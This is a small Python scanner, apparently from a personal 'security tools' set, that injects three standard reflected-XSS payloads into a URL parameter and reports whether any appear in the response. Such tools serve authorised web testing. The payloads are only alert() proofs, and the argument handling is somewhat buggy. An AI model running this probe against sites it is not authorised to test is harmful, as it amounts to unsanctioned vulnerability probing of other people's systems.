#!/usr/bin/env python3
"""
XSS Detector - Fahril Security Tools
Usage: python xss_detector.py <url> --parameter <param>
"""

import requests
import sys

payloads = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert(1)>",
    "\"><script>alert(1)</script>",
]

def scan_xss(url, param):
    for payload in payloads:
        test_url = f"{url}?{param}={payload}"
        r = requests.get(test_url)
        if payload in r.text:
            print(f"[!] XSS Found! Payload: {payload}")
            return True
    print("[-] No XSS detected")
    return False

if __name__ == "__main__":
    if len(sys.argv) < 3:
        print("Usage: python xss_detector.py <url> --parameter <param>")
    else:
        scan_xss(sys.argv[1], sys.argv[3])